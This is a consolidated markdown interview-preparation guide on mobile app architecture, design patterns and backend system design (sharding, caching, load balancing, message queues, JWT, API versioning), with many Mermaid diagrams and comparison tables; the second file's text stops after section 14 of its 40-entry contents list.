    style I fill:#22c55e,color:#fff
    style E fill:#1e40af,color:#fff
    style R fill:#f59e0b,color:#fff
```

### Clean Architecture Layers

```mermaid
flowchart TD
    subgraph Outer ["Outer Layer — Infrastructure"]
        UI["UI / Views\n(React, SwiftUI, Compose)"]
        DB["Database\n(Room, Core Data, SQLite)"]
        NET["Network\n(Retrofit, URLSession)"]
    end

    subgraph Middle ["Interface Adapters"]
        CTRL["Controllers / Presenters / ViewModels"]
        REPO["Repository Implementations"]
        MAP["Data Mappers (DTO → Domain)"]
    end

    subgraph Inner ["Application Business Logic"]
        UC["Use Cases\n(app-specific business rules)"]
    end

    subgraph Core ["Core — Domain"]
        ENT["Entities\n(enterprise business rules)\nRarely change"]
    end

    Outer --> Middle --> Inner --> Core
    Note["Dependency Rule:\nouter depends on inner\nINNER NEVER knows about outer"]

    style UI fill:#ef4444,color:#fff
    style ENT fill:#22c55e,color:#fff
    style UC fill:#0078D4,color:#fff
    style Note fill:#f59e0b,color:#fff
```

### Pattern Comparison

| Pattern | Best For | Key Benefit | Key Con |
|---|---|---|---|
| **MVC** | Small apps, rapid prototyping | Simple, well-known | Fat controller; View+Model coupling |
| **MVP** | Medium apps, high testability | Pure passive View | Fat Presenter risk |
| **MVVM** | Apps with complex UI state, reactive data | Two-way binding; ViewModel survives rotation | Overkill for simple screens |
| **MVI** | Predictable state machines, Redux-style | Immutable state; easy to debug/test | More boilerplate; learning curve |
| **VIPER** | Large iOS apps with multiple teams | Maximum separation of concerns | Heavy boilerplate |
| **Clean Architecture** | Enterprise apps, long-lived codebases | Framework-agnostic core; highly testable | High initial complexity |

---

## 17. GoF Design Patterns

### Pattern Taxonomy

```mermaid
flowchart TD
    GOF["Gang of Four\nDesign Patterns (23)"] --> CREAT["Creational\n(Object Creation)"]
    GOF --> STRUCT["Structural\n(Composition)"]
    GOF --> BEHAV["Behavioral\n(Communication)"]

    CREAT --> S["Singleton\nFactory Method\nAbstract Factory\nBuilder\nPrototype"]
    STRUCT --> ST["Facade\nAdapter\nDecorator\nProxy\nComposite\nBridge\nFlyweight"]
    BEHAV --> B["Observer\nStrategy\nCommand\nChain of Responsibility\nMediator\nMemento\nInterpreter\nVisitor\nTemplate Method\nIterator\nState"]

    style GOF fill:#0f172a,color:#fff
    style CREAT fill:#0078D4,color:#fff
    style STRUCT fill:#8b5cf6,color:#fff
    style BEHAV fill:#22c55e,color:#fff
```

### Most Common Mobile Patterns

| Pattern | Category | Mobile Use Case | Example |
|---|---|---|---|
| **Singleton** | Creational | Network manager, Logger, Analytics | `NetworkManager.shared`, `Logger.instance` |
| **Builder** | Creational | Complex object construction with optional params | `URLRequest.Builder`, `AlertDialog.Builder` (Android) |
| **Factory** | Creational | Create objects based on type without specifying class | `ViewControllerFactory.make(type:)` |
| **Observer** | Behavioral | Data binding, event handling | `NotificationCenter`, `LiveData`, SwiftUI `@Published` |
| **Strategy** | Behavioral | Swappable algorithm at runtime | Payment strategy (card/PayPal/Apple Pay) |
| **Facade** | Structural | Simplify complex subsystem | `NetworkLayer` hiding URLSession details |
| **Adapter** | Structural | Bridge incompatible interfaces | Wrapping third-party SDK in your own protocol |
| **Decorator** | Structural | Add behavior without subclassing | `UIView` layer decorators, middleware chains |

---

## 18. SOLID Principles for Mobile

### SOLID Quick Reference

```mermaid
flowchart TD
    SOLID["SOLID Principles"] --> SRP["S — Single Responsibility\nA class should have only ONE reason to change\nProblem: Massive ViewController (iOS)\nSolution: Separate networking, parsing, UI logic"]
    SOLID --> OCP["O — Open/Closed\nOpen for extension, closed for modification\nProblem: Endless if/else for cell types\nSolution: Protocol-based configurable cells"]
    SOLID --> LSP["L — Liskov Substitution\nSubtypes must be substitutable for their base\nProblem: Subclass that breaks parent contract\nSolution: Proper protocol conformance"]
    SOLID --> ISP["I — Interface Segregation\nDon't force classes to implement unused methods\nProblem: Huge ChatProtocol\nSolution: Split into smaller focused protocols"]
    SOLID --> DIP["D — Dependency Inversion\nHigh-level modules depend on abstractions\nProblem: ViewController directly imports CoreData\nSolution: FeedProvider protocol — both depend on abstraction"]

    style SRP fill:#0078D4,color:#fff
    style OCP fill:#22c55e,color:#fff
    style LSP fill:#8b5cf6,color:#fff
    style ISP fill:#f59e0b,color:#fff
    style DIP fill:#22c55e,color:#fff
```

### Dependency Injection

```mermaid
flowchart LR
    subgraph Without_DI ["Without DI (Tight Coupling)"]
        VC1["ViewController"] -->|"Creates directly"| CD["CoreData\n(specific implementation)"]
    end

    subgraph With_DI ["With DI (Loose Coupling)"]
        VC2["ViewController"] -->|"Depends on abstraction"| FP["FeedProvider\n(protocol/interface)"]
        FP -->|"Concrete impl injected"| CD2["CoreDataFeedProvider"]
        FP -->|"Test impl injected"| MOCK["MockFeedProvider"]
    end

    style CD fill:#ef4444,color:#fff
    style FP fill:#22c55e,color:#fff
    style CD2 fill:#0078D4,color:#fff
    style MOCK fill:#8b5cf6,color:#fff
```

| DI Tool | Platform | Notes |
|---|---|---|
| Manual DI (constructor injection) | iOS / Android | Best for small apps; explicit, no magic |
| **Swinject** | iOS | Type-safe DI container for Swift |
| **Hilt** | Android | Official Jetpack DI; Dagger under the hood |
| **Dagger** | Android | Compile-time, powerful, steeper learning curve |

---

## 19. Advanced Topics

### On-Device Machine Learning

```mermaid
flowchart LR
    subgraph OnDevice ["On-Device ML"]
        IOS_ML["iOS: Core ML\nPre-trained model .mlmodel\nObjective-C / Swift API\nOptimized for Apple Silicon"]
        AND_ML["Android: TensorFlow Lite\n.tflite model\nKotlin / Java API\nGPU / NPU acceleration"]
    end

    subgraph Benefits ["Benefits vs Cloud ML"]
        PRIV["Privacy: data never leaves device"]
        SPEED["Speed: no network round-trip"]
        OFFLINE["Offline: works without internet"]
    end

    style IOS_ML fill:#0078D4,color:#fff
    style AND_ML fill:#22c55e,color:#fff
    style PRIV fill:#22c55e,color:#fff
    style SPEED fill:#22c55e,color:#fff
    style OFFLINE fill:#22c55e,color:#fff
```

### Advanced Topics Summary

| Topic | iOS | Android | Key Consideration |
|---|---|---|---|
| **On-Device ML** | Core ML | TensorFlow Lite | Model size vs accuracy trade-off |
| **AR** | ARKit | ARCore | Plane detection, anchors, lighting |
| **VR** | Vision Pro (RealityKit) | Cardboard / standalone HMDs | Comfort, motion sickness |
| **Wearables** | WatchKit (watchOS) | Wear OS | Limited display, battery, input |
| **Foldables** | iPad multi-window | WindowSizeClass (Compose) | Seamless layout transitions |
| **Server-Driven UI** | Codable-driven rendering | JSON-driven component tree | Update UI without app update |
| **Cross-Platform** | React Native / Flutter / Xamarin | Same | Trade-off: dev speed vs native feel |
| **i18n** | Localizable.strings, RTL layouts | strings.xml, RTL support | Date/currency/text direction |

---

## 20. Interview Strategy

### RADIO Framework for System Design Interviews

```mermaid
flowchart TD
    R["R — Requirements\n• Functional: What the app does\n• Non-Functional: offline, bandwidth,\n  battery, 60fps, consistency, scale"] --> A
    A["A — Architecture\n• High-level component diagram\n• MVC/MVVM/Clean as starting point\n• Client, API, Controller, Model, View"] --> D
    D["D — Data Model & API\n• Define key data types\n• Choose: REST / GraphQL / WebSocket\n• Design API contracts"] --> I
    I["I — Interface / Optimizations\n• Network: caching, batching, HTTP/2\n• Rendering: lazy load, virtualization\n• App: offline support, pagination"] --> O
    O["O — Observability & Security\n• Logging, crash reporting, metrics\n• Auth, CORS, XSS prevention\n• Privacy compliance"]

    style R fill:#0078D4,color:#fff
    style A fill:#8b5cf6,color:#fff
    style D fill:#22c55e,color:#fff
    style I fill:#f59e0b,color:#fff
    style O fill:#ef4444,color:#fff
```

### Non-Functional Requirements Checklist

| NFR | Questions to ask | Mobile implication |
|---|---|---|
| **Offline mode** | Which features must work offline? What data to cache? | SQLite + sync queue; WorkManager / URLSession background |
| **Bandwidth** | Mobile data costs; slow networks (2G/3G) | Delta updates, image compression, pagination |
| **Battery** | Background location? Push vs polling? | WorkManager batch jobs; avoid wake locks |
| **Scroll performance** | FPS = 60; Long lists? | RecyclerView / LazyColumn; avoid heavy main-thread work |
| **Data consistency** | Strong (chat) or eventual (feed)? | WebSockets for strong; polling/SSE for eventual |
| **Scale** | DAU? Peak load? | Server concerns, but affects caching strategy |
| **Authentication** | Which login methods? Token refresh? | Keychain + refresh token flow |

### Interview Talking Point — Common Red Flags

| Red Flag | Correct Approach |
|---|---|
| "We call the API on the main thread" | Always async; use coroutines / async-await / GCD background queue |
| "We store auth tokens in UserDefaults" | Use Keychain (iOS) or EncryptedSharedPreferences (Android) |
| "We reload all data on every app open" | Cache aggressively; use ETag / TTL; only fetch delta |
| "We request all permissions at launch" | Request permissions just-in-time, when the feature is first used |
| "We use offset pagination for the news feed" | Use cursor pagination for dynamic, frequently-updated datasets |
| "We do heavy computation in cellForRow / onBindViewHolder" | Pre-compute off-screen; main thread for display only |


---

<a id="document-002"></a>
## Source: `consolidated_backup_20260705_012106\ui-frontend-architecture.md`

> Source content follows verbatim. The archived source is the canonical copy.

# UI & Frontend Architecture — Complete Guide
> **Consolidated From:** Description-UI-Questions-Clean.md, Description-UI-Architecture-Complete.md, Description-Questions-Complete.md, Description-Questions2-Complete.md
> **Topics Covered:** UI interview questions, rendering strategies, module federation, CQRS, headless architecture, CSS/WCAG/ARIA, PWA, critical rendering path, Android deep-dive, RADIO framework, design-patterns Q&A
> **Consolidation Date:** 2026-07-04
> **Original Documents:** 4 → **Content Preserved:** 100%

---

> Clean, lightweight reference guide with all concepts and diagrams.

---

## Table of Contents

1. [Sharding](#1-sharding)
2. [Auto Scaler & Load Balancers](#2-auto-scaler--load-balancers)
3. [Redis Cache](#3-redis-cache)
4. [AWS Elasticsearch & ELK Stack](#4-aws-elasticsearch--elk-stack)
5. [Resilience4j & Circuit Breaker](#5-resilience4j--circuit-breaker)
6. [High-Level Design (HLD) Concepts](#6-high-level-design-hld-concepts)
7. [Database In-Depth](#7-database-in-depth)
8. [Cache](#8-cache)
9. [Load Balancers – Deep Dive](#9-load-balancers--deep-dive)
10. [Networks](#10-networks)
11. [Monolith vs. Microservice](#11-monolith-vs-microservice)
12. [Message Queue](#12-message-queue)
13. [Security (Backend)](#13-security-backend)
14. [API Evolution & Backward Compatibility](#14-api-evolution--backward-compatibility)
15. [Retry Policies](#15-retry-policies)
16. [Swift (iOS)](#16-swift-ios)
17. [Security Best Practices for UI/Frontend](#17-security-best-practices-for-uifrontend)
18. [Performance & Optimization](#18-performance--optimization)
19. [Testing](#19-testing)
20. [Frontend Architecture Patterns](#20-frontend-architecture-patterns)
21. [Modern Architectural Styles](#21-modern-architectural-styles)
22. [UI Design Concepts](#22-ui-design-concepts)
23. [Data Model & API Model](#23-data-model--api-model)
24. [API Models & Communication Styles](#24-api-models--communication-styles)
25. [Module Federation & MFE](#25-module-federation--mfe)
26. [BFF – Backend for Frontend](#26-bff--backend-for-frontend)
27. [GraphQL](#27-graphql)
28. [gRPC](#28-grpc)
29. [Domain-Driven Architecture](#29-domain-driven-architecture)
30. [Pagination (Offset vs. Cursor)](#30-pagination-offset-vs-cursor)
31. [Debouncing & Throttling](#31-debouncing--throttling)
32. [SSE & Infinite Scroll](#32-sse--infinite-scroll)
33. [Design Patterns & Anti-Patterns](#33-design-patterns--anti-patterns)
34. [Clean Architecture](#34-clean-architecture)
35. [Composable Architecture (TCA)](#35-composable-architecture-tca)
36. [Android Concepts](#36-android-concepts)
37. [Eventual Consistency & Event Sourcing](#37-eventual-consistency--event-sourcing)
38. [Tree Shaking & Lightweight Injection Token](#38-tree-shaking--lightweight-injection-token)
39. [Elasticsearch & ELK Stack](#39-elasticsearch--elk-stack)
40. [ANR vs. Crash (Android)](#40-anr-vs-crash-android)

---

## 1. Sharding

**Sharding** is a **database partitioning technique** that splits very large databases into smaller, faster, more easily managed parts called **shards**. Each shard contains a subset of the total data and operates independently on its own hardware.

### Diagram

```mermaid
graph TD
    Client["Client Request"] --> Router["Shard Router\n(Query Routing Layer)"]
    Router -->|"username A–M"| ShardA["🗄️ Shard A\nUsers A-M"]
    Router -->|"username N–Z"| ShardB["🗄️ Shard B\nUsers N-Z"]
    Router -->|"Geo: Asia"| ShardC["🗄️ Shard C\nAsian Users"]

    style Router fill:#2563eb,color:#fff
    style ShardA fill:#059669,color:#fff
    style ShardB fill:#059669,color:#fff
    style ShardC fill:#059669,color:#fff
```

### Why Use Sharding?
- **Improved Performance:** Querying smaller datasets is faster.
- **Increased Scalability:** Add more shards as data grows.
- **Higher Availability:** If one shard goes down, others remain operational.
- **Easier Management:** Smaller databases are easier to back up and restore.

### Sharding Strategies

| Strategy | How it works | Best for |
|---|---|---|
| **Range-based** | Split by value range (e.g., A–M, N–Z) | Sequential data |
| **Hash-based** | Hash the key, assign to shard by modulo | Even distribution |
| **Directory-based** | Lookup table maps key → shard | Flexible routing |

### Key Considerations
- **Sharding Key:** Critical choice — poor key leads to hot spots.
- **Query Routing:** Must know which shard(s) to query.
- **Data Consistency:** Cross-shard transactions are complex (two-phase commit).
- **Rebalancing:** Adding/removing shards requires data movement.

> **Interview Language:** "Sharding is a **horizontal partitioning** technique. We split a large database into independent databases called **shards**. The **sharding key** is critical — a bad choice leads to **hot spots**. Strategies include range-based, hash-based, and directory-based sharding, each with tradeoffs."

---

## 2. Auto Scaler & Load Balancers

### Auto Scaler

An **Auto Scaler** automatically adjusts the number of running instances based on real-time metrics (CPU, memory, custom metrics).

```mermaid
graph LR
    Monitor["📊 Metrics Monitor\nCPU > 70%?"] -->|"Scale Out"| AS["Auto Scaler"]
    AS -->|"Add Instance"| Pool["Instance Pool\nMin: 2 | Max: 10"]
    Pool --> I1["Instance 1"]
    Pool --> I2["Instance 2"]
    Pool --> I3["Instance 3 (new)"]
    Monitor2["📊 CPU < 30%?"] -->|"Scale In"| AS

    style AS fill:#7c3aed,color:#fff
    style Pool fill:#0369a1,color:#fff
```

**Scaling Policy Example:**
- Minimum instances: **2**
- Maximum instances: **10**
- Scale up: CPU > 70% for 5 minutes → add 1 instance
- Scale down: CPU < 30% for 5 minutes → remove 1 instance

### Load Balancer

A **Load Balancer** acts as a traffic director, distributing incoming requests across multiple backend servers.

```mermaid
graph TD
    Users["👤 Users"] --> LB["⚖️ Load Balancer\n(Health Checks + Routing)"]
    LB -->|"Round Robin / Least Conn"| S1["🖥️ Server 1"]
    LB -->|"Round Robin / Least Conn"| S2["🖥️ Server 2"]
    LB -->|"Round Robin / Least Conn"| S3["🖥️ Server 3"]
    LB -.->|"❌ Unhealthy"| S4["🖥️ Server 4\n(down)"]

    style LB fill:#dc2626,color:#fff
    style S4 fill:#6b7280,color:#fff
```

### Load Balancing Algorithms

| Algorithm | How it works | Use case |
|---|---|---|
| **Round Robin** | Sequential distribution | Equal-capacity servers |
| **Least Connections** | Route to server with fewest active connections | Variable request duration |
| **Weighted Round Robin** | Weight by server capacity | Mixed-capacity servers |
| **IP Hash** | Hash client IP → always same server | Session persistence |

### Auto Scaler + Load Balancer Together

```mermaid
sequenceDiagram
    participant Traffic
    participant LB as Load Balancer
    participant AS as Auto Scaler
    participant Servers as Server Pool

    Traffic->>LB: Surge in requests
    LB->>Servers: Distributes across existing servers
    LB->>AS: CPU utilization > 70%
    AS->>Servers: Spins up 2 new instances
    Servers->>LB: Registers new instances
    LB->>Servers: Now distributes across all instances
```

> **Interview Language:** "Auto Scalers and Load Balancers work together. The Load Balancer **distributes traffic** to healthy instances, and the Auto Scaler **adjusts the pool size** based on demand. Together they provide **elastic, highly available** applications."

---

## 3. Redis Cache

**Redis** is an **in-memory data store** used as a high-performance cache. It stores frequently accessed data in RAM to reduce database load and latency.

### Cache-Aside Pattern

```mermaid
flowchart LR
    App["Application"] -->|"1. Check cache"| Redis["🔴 Redis Cache"]
    Redis -->|"Cache HIT ✅"| App
    Redis -->|"Cache MISS ❌"| DB["🗄️ Database"]
    DB -->|"2. Fetch data"| App
    App -->|"3. Store in cache + TTL"| Redis

    style Redis fill:#dc2626,color:#fff
    style DB fill:#1e40af,color:#fff
```

- **Cache Hit:** Data found in Redis → returned instantly.
- **Cache Miss:** Fetch from DB, serve user, store in Redis with TTL.
- **TTL (Time to Live):** Auto-expires stale data.

> **Interview Language:** "Redis is an **in-memory key-value store** for caching. We implement a **cache-aside pattern**: check cache first, on a miss retrieve from the database and populate the cache. We set **TTL** to prevent stale data."

---

## 4. AWS Elasticsearch & ELK Stack

### AWS Elasticsearch (OpenSearch)
A managed, distributed **RESTful search and analytics engine** built on Apache Lucene. Uses an **inverted index** for fast full-text search.

**Use cases:** Product search, log analysis, monitoring, autocomplete.

### ELK Stack Architecture

```mermaid
graph LR
    subgraph Sources["Log Sources"]
        App1["Service A"]
        App2["Service B"]
        App3["Service C"]
    end

    App1 --> Logstash["🔧 Logstash\nIngest, parse,\ntransform logs"]
    App2 --> Logstash
    App3 --> Logstash
    Logstash --> ES["🔍 Elasticsearch\nIndex & store\n(inverted index)"]
    ES --> Kibana["📊 Kibana\nVisualize,\ndashboards, alerts"]

    style Logstash fill:#f59e0b,color:#000
    style ES fill:#0ea5e9,color:#fff
    style Kibana fill:#7c3aed,color:#fff
```

| Component | Role |
|---|---|
| **Elasticsearch** | Distributed search & storage engine |
| **Logstash** | Data pipeline — ingest, parse, transform |
| **Kibana** | Visualization, dashboards, querying |

> **Interview Language:** "The ELK stack provides **centralized logging**. Logstash is the **data pipeline**, Elasticsearch is the **search & storage engine**, and Kibana is the **visualization tool**. It gives observability across a distributed system."

---

## 5. Resilience4j & Circuit Breaker

**Resilience4j** is a lightweight **fault tolerance library** for Java that prevents cascading failures in microservices.

### Circuit Breaker State Machine

```mermaid
stateDiagram-v2
    [*] --> CLOSED: Initial state
    CLOSED --> OPEN: Failure threshold exceeded\n(e.g., 50% fail in 10 calls)
    OPEN --> HALF_OPEN: Wait timeout elapsed\n(e.g., 60 seconds)
    HALF_OPEN --> CLOSED: Test requests succeed ✅
    HALF_OPEN --> OPEN: Test requests fail ❌

    note right of CLOSED: All requests pass through
    note right of OPEN: Requests fail immediately (fast fail)
    note right of HALF_OPEN: Limited test requests allowed
```

### Resilience4j Modules

| Module | Purpose |
|---|---|
| **Circuit Breaker** | Stop calling a failing dependency (fast fail) |
| **Retry** | Automatically retry transient failures |
| **Rate Limiter** | Limit calls per time period |
| **Bulkhead** | Isolate resources (thread pool per service) |
| **Time Limiter** | Set timeout on calls |

> **Interview Language:** "Resilience4j prevents **cascading failures**. The **Circuit Breaker** trips when failures exceed a threshold, **fails fast** instead of waiting for timeout, and then **re-tests** in HALF-OPEN state. **Retry** handles transient failures. **Bulkhead** isolates resources."

---

## 6. High-Level Design (HLD) Concepts

### System Components Overview

```mermaid
graph TB
    Users["👤 Users"] --> DNS["🌐 DNS\nDomain → IP resolution"]
    DNS --> CDN["🚀 CDN\nEdge caching\nStatic assets"]
    CDN --> LB2["⚖️ Load Balancer\nTraffic distribution"]
    LB2 --> FwdProxy["Forward Proxy\n(Client side)"]
    LB2 --> RevProxy["Reverse Proxy\n(Server side)"]
    RevProxy --> AG["🔑 API Gateway\nAuth, Rate limit\nRouting, Logging"]
    AG --> SvcA["Service A"]
    AG --> SvcB["Service B"]
    AG --> SvcC["Serverless Fn\n(AWS Lambda)"]
    SvcA --> DB2["🗄️ Database"]
    SvcB --> DB2

    style AG fill:#dc2626,color:#fff
    style CDN fill:#059669,color:#fff
    style DNS fill:#7c3aed,color:#fff
```

### Key HLD Concepts

**Servers** – Process client requests; return responses (HTML, JSON, files).

**DNS** – Internet's phonebook. Maps domain names → IP addresses. Hierarchical & distributed.

**Proxy vs Reverse Proxy**
- **Forward Proxy:** Sits in front of clients. Hides client identity (VPNs, corporate proxies).
- **Reverse Proxy:** Sits in front of servers. Provides load balancing, SSL termination, security. (Nginx, Cloudflare)

**Serverless** – Cloud provider manages infrastructure. Code runs on-demand. Pay per execution. (AWS Lambda, Azure Functions)

**API Gateway** – Single entry point for all API calls. Handles auth, rate limiting, routing, logging.

**Tier Architecture**

```mermaid
graph LR
    P["🖥️ Presentation Tier\n(Browser / Mobile App)"] --> A["⚙️ Application Tier\n(Business Logic / API Server)"]
    A --> D["🗄️ Data Tier\n(Database)"]
```

**Horizontal vs Vertical Scaling**

| | Vertical (Scale Up) | Horizontal (Scale Out) |
|---|---|---|
| **Approach** | Add more CPU/RAM to 1 machine | Add more machines |
| **Limit** | Hard ceiling on hardware | Virtually unlimited |
| **Failure** | Single point of failure | Fault tolerant |
| **Cost** | Expensive at scale | Cost effective |
| **Complexity** | Simple | Requires LB + coordination |

> **Interview Language:** "We prefer **horizontal scaling** — it avoids a single point of failure and allows virtually unlimited traffic via adding more machines behind a load balancer."

---

## 7. Database In-Depth

### CAP Theorem

```mermaid
graph TD
    CAP["CAP Theorem\n(Pick 2 of 3)"]
    CAP --> C["Consistency\nEvery read gets\nthe latest write"]
    CAP --> A["Availability\nEvery request\ngets a response"]
    CAP --> P["Partition Tolerance\nSystem works despite\nnetwork failures"]

    C & P --> CP["CP Systems\nPostgres, MongoDB\nHBase, ZooKeeper"]
    A & P --> AP["AP Systems\nCassandra, CouchDB\nDynamoDB"]
    C & A --> CA["CA Systems\n(Not distributed)\nMySQL (single node)"]

    style CAP fill:#0f172a,color:#fff
    style CP fill:#1e40af,color:#fff
    style AP fill:#059669,color:#fff
    style CA fill:#dc2626,color:#fff
```

> In a distributed system, **Partition Tolerance is mandatory** → you must choose between **CP** or **AP**.

### Database Index
A data structure (B-tree, hash) that allows **fast lookups** — like a book's index. Speeds up reads but adds overhead on writes (index must also be updated).

### Data Replication

```mermaid
graph LR
    Primary["🗄️ Primary\n(Master)\nAll WRITEs"] -->|"Async replication"| R1["📖 Replica 1\nREADs only"]
    Primary -->|"Async replication"| R2["📖 Replica 2\nREADs only"]
    Primary -->|"Async replication"| R3["📖 Replica 3\nHot Standby"]
```

- **Read replicas** – Distribute read load.
- **Hot standby** – Instant failover if primary fails.

### SQL vs NoSQL

| Feature | SQL | NoSQL |
|---|---|---|
| **Schema** | Fixed, relational | Flexible, dynamic |
| **Consistency** | Strong (ACID) | Eventual (BASE) |
| **Scale** | Vertical (mainly) | Horizontal |
| **Joins** | Native | Manual / denormalized |
| **Examples** | PostgreSQL, MySQL | MongoDB, Cassandra, Redis |
| **Best for** | Banking, ERP, complex queries | Social feeds, logs, real-time |

---

## 8. Cache

### Cache Placement Layers

```mermaid
graph TD
    User2["👤 User"] --> Browser["Browser Cache\n(Static assets: CSS, JS, images)"]
    Browser --> CDN2["CDN / Edge Cache\n(Geographically close\nstatic + semi-static content)"]
    CDN2 --> AppCache["Application Cache\n(Redis / Memcached)\nDynamic data: user profiles, sessions"]
    AppCache --> DBCache["Database Cache\n(Query result cache\nBuffer pool)"]
    DBCache --> DB3["🗄️ Primary Database"]

    style AppCache fill:#dc2626,color:#fff
    style CDN2 fill:#059669,color:#fff
```

### Redis vs Memcached

| Feature | Redis | Memcached |
|---|---|---|
| **Data types** | Strings, Lists, Sets, Hashes, Sorted Sets | Strings only |
| **Persistence** | ✅ RDB / AOF snapshots | ❌ |
| **Replication** | ✅ | ❌ |
| **Cluster** | ✅ | ✅ (simple) |
| **Use case** | Advanced caching, sessions, queues, pub-sub | Simple high-speed caching |

### Cache Invalidation Strategies

| Strategy | How it works | Risk |
|---|---|---|
| **TTL (Time-based)** | Auto-expire after N seconds | Stale data during TTL window |
| **Write-through** | Write to cache AND DB simultaneously | Slightly slower writes |
| **Write-back** | Write to cache; DB updated async | Data loss if cache fails |
| **Manual invalidation** | App explicitly deletes cache on write | Developer overhead |

### Cache Eviction Policies
- **LRU (Least Recently Used):** Evict the item not accessed for the longest time. Most common.
- **LFU (Least Frequently Used):** Evict the item with lowest access count.

---

## 9. Load Balancers – Deep Dive

### Layer 4 vs Layer 7

```mermaid
graph LR
    subgraph L4["Layer 4 (Transport)"]
        L4In["TCP/UDP traffic"] --> L4LB["Routes by\nIP + Port\n(Fast, simple)"]
        L4LB --> L4S1["Server 1"]
        L4LB --> L4S2["Server 2"]
    end
    subgraph L7["Layer 7 (Application)"]
        L7In["HTTP/HTTPS"] --> L7LB["Routes by\nURL, Headers, Cookies\n(Smart, flexible)"]
        L7LB -->|"/api/*"| L7S1["API Servers"]
        L7LB -->|"/images/*"| L7S2["Image Servers"]
        L7LB -->|"/static/*"| L7S3["CDN / Static"]
    end
```

### Consistent Hashing

```mermaid
graph TD
    Ring["🔄 Consistent Hash Ring"]
    Ring --> S1H["Server 1\n(position 0°)"]
    Ring --> S2H["Server 2\n(position 120°)"]
    Ring --> S3H["Server 3\n(position 240°)"]
    Ring -.->|"Key hashes to nearest clockwise server"| Key["Data Key"]
```

**Key benefit:** When a server is added/removed, only keys near that server are remapped (not all keys). Minimizes cache invalidation.

### Rate Limiting
Controls how many requests a client can make in a time window. Returns **429 Too Many Requests** when exceeded. Prevents DDoS and abuse.

---

## 10. Networks

### TCP vs UDP

```mermaid
graph LR
    subgraph TCP["TCP – Reliable"]
        direction TB
        T1["SYN →"] --> T2["← SYN-ACK"]
        T2 --> T3["ACK →\n(3-way handshake)"]
        T3 --> T4["Data transfer\nwith acknowledgements"]
    end
    subgraph UDP["UDP – Fast"]
        direction TB
        U1["Data sent\nNo handshake\nNo guarantees"]
    end
```

| Protocol | Type | Speed | Reliability | Use Cases |
|---|---|---|---|---|
| **TCP** | Connection-oriented | Slower | ✅ Reliable, ordered | HTTP, email, file transfer |
| **UDP** | Connectionless | Faster | ❌ No guarantee | Video streaming, gaming, VoIP |

### HTTP vs HTTPS
- **HTTP** – Plain text. Vulnerable to eavesdropping.
- **HTTPS** – HTTP + TLS/SSL encryption. Prevents MITM attacks. Required for all production services.

### WebSockets vs SSE vs Long Polling

```mermaid
graph LR
    WS["WebSockets\n🔄 Bidirectional\nFull-duplex\nReal-time chat, gaming"] 
    SSE2["Server-Sent Events\n⬇️ Server → Client only\nSimple, auto-reconnect\nLive feeds, notifications"]
    LP["Long Polling\n🔁 Client polls server\nServer holds until data ready\nFallback for old browsers"]
```

---

## 11. Monolith vs. Microservice

```mermaid
graph TD
    subgraph Monolith["🧱 Monolith"]
        M_UI["UI Layer"]
        M_BL["Business Logic"]
        M_DB["Data Layer"]
        M_UI --- M_BL --- M_DB
    end

    subgraph Micro["🔧 Microservices"]
        UserSvc["User Service"]
        OrderSvc["Order Service"]
        PaySvc["Payment Service"]
        NotifSvc["Notification Service"]
        UserSvc --- MQ2["Message Bus / API Gateway"]
        OrderSvc --- MQ2
        PaySvc --- MQ2
        NotifSvc --- MQ2
    end
```

### Trade-offs

| | Monolith | Microservices |
|---|---|---|
| **Deployment** | Single deploy unit | Independent per service |
| **Scaling** | Scale the whole app | Scale individual services |
| **Complexity** | Simple to start | High operational overhead |
| **Technology** | Single stack | Polyglot (each service can differ) |
| **Failures** | One failure = whole app | Isolated failure |
| **Transactions** | ACID | Eventual consistency, sagas |

### Containerization (Docker)
Packages application + all dependencies into a portable **container**. Eliminates "works on my machine" issues. Core to CI/CD pipelines.

---

## 12. Message Queue

### Sync vs Async

```mermaid
sequenceDiagram
    participant Client
    participant Service
    participant Queue
    participant Worker

    Note over Client,Service: Synchronous
    Client->>Service: Request
    Service-->>Client: Wait... Response

    Note over Client,Queue: Asynchronous
    Client->>Queue: Publish event
    Queue-->>Client: "Received" (immediate)
    Queue->>Worker: Process later
```

### Pub-Sub Model

```mermaid
graph LR
    Publisher["📢 Publisher\n(Order Service)"] --> Topic["📌 Topic: order.placed"]
    Topic --> Sub1["📦 Inventory Service"]
    Topic --> Sub2["🚚 Shipping Service"]
    Topic --> Sub3["💰 Billing Service"]

    style Topic fill:#f59e0b,color:#000
```

### Reliable Messaging: Retry + DLQ

```mermaid
flowchart LR
    Msg["Message"] --> Consumer["Consumer"]
    Consumer -->|"Success ✅"| ACK["Acknowledge\n(Delete from queue)"]
    Consumer -->|"Fail ❌"| Retry["Retry (up to N times)"]
    Retry -->|"Max retries exceeded"| DLQ["☠️ Dead Letter Queue\n(manual inspection)"]
```

### Message Broker Comparison

| Tool | Type | Model | Best for |
|---|---|---|---|
| **Kafka** | Streaming platform | Pull, log-based | High-throughput pipelines, event streaming |
| **RabbitMQ** | Message broker | Push, AMQP | Complex routing, guaranteed delivery |
| **AWS SQS** | Managed queue | Pull | Decoupling microservices (1-to-1) |
| **AWS SNS** | Managed pub-sub | Push | Fan-out notifications (1-to-many) |

### Idempotency
An operation that can be performed multiple times with the **same result** as once. Critical for retry safety.
> Example: Payment API with a unique `transaction_id` — duplicate requests are ignored.

---

## 13. Security (Backend)

### Authentication vs Authorization

```mermaid
graph LR
    Login["Login Request"] --> AuthN["Authentication\n'Who are you?'\nVerify credentials"]
    AuthN -->|"Valid"| Token["Issue JWT Token"]
    Token --> Request["API Request + Token"]
    Request --> AuthZ["Authorization\n'What can you do?'\nCheck permissions"]
    AuthZ -->|"Allowed"| Resource["Access Resource"]
    AuthZ -->|"Denied"| Forbidden["403 Forbidden"]

    style AuthN fill:#0369a1,color:#fff
    style AuthZ fill:#7c3aed,color:#fff
```

### JWT Structure
```
Header.Payload.Signature

Header:  { "alg": "HS256", "typ": "JWT" }
Payload: { "sub": "user123", "role": "admin", "exp": 1719000000 }
Signature: HMACSHA256(base64(header) + "." + base64(payload), secret)
```

### OAuth 2.0 Flow
See the [AI Architect concepts guide](./AI_Architect_Interview_Concepts.md#14-security--oauth-jwt-iam) for the full OAuth sequence diagram.

---

## 14. API Evolution & Backward Compatibility

**Backward Compatibility** means a new API version must not break existing clients.

### Strategies

| Strategy | How | Example |
|---|---|---|
| **URI versioning** | Version in path | `/api/v1/users` → `/api/v2/users` |
| **Header versioning** | Custom header | `Accept: application/vnd.myapi.v2+json` |
| **Query param** | Version as param | `/users?version=2` |
| **Additive changes** | Only add new fields | Safe — old clients ignore new fields |

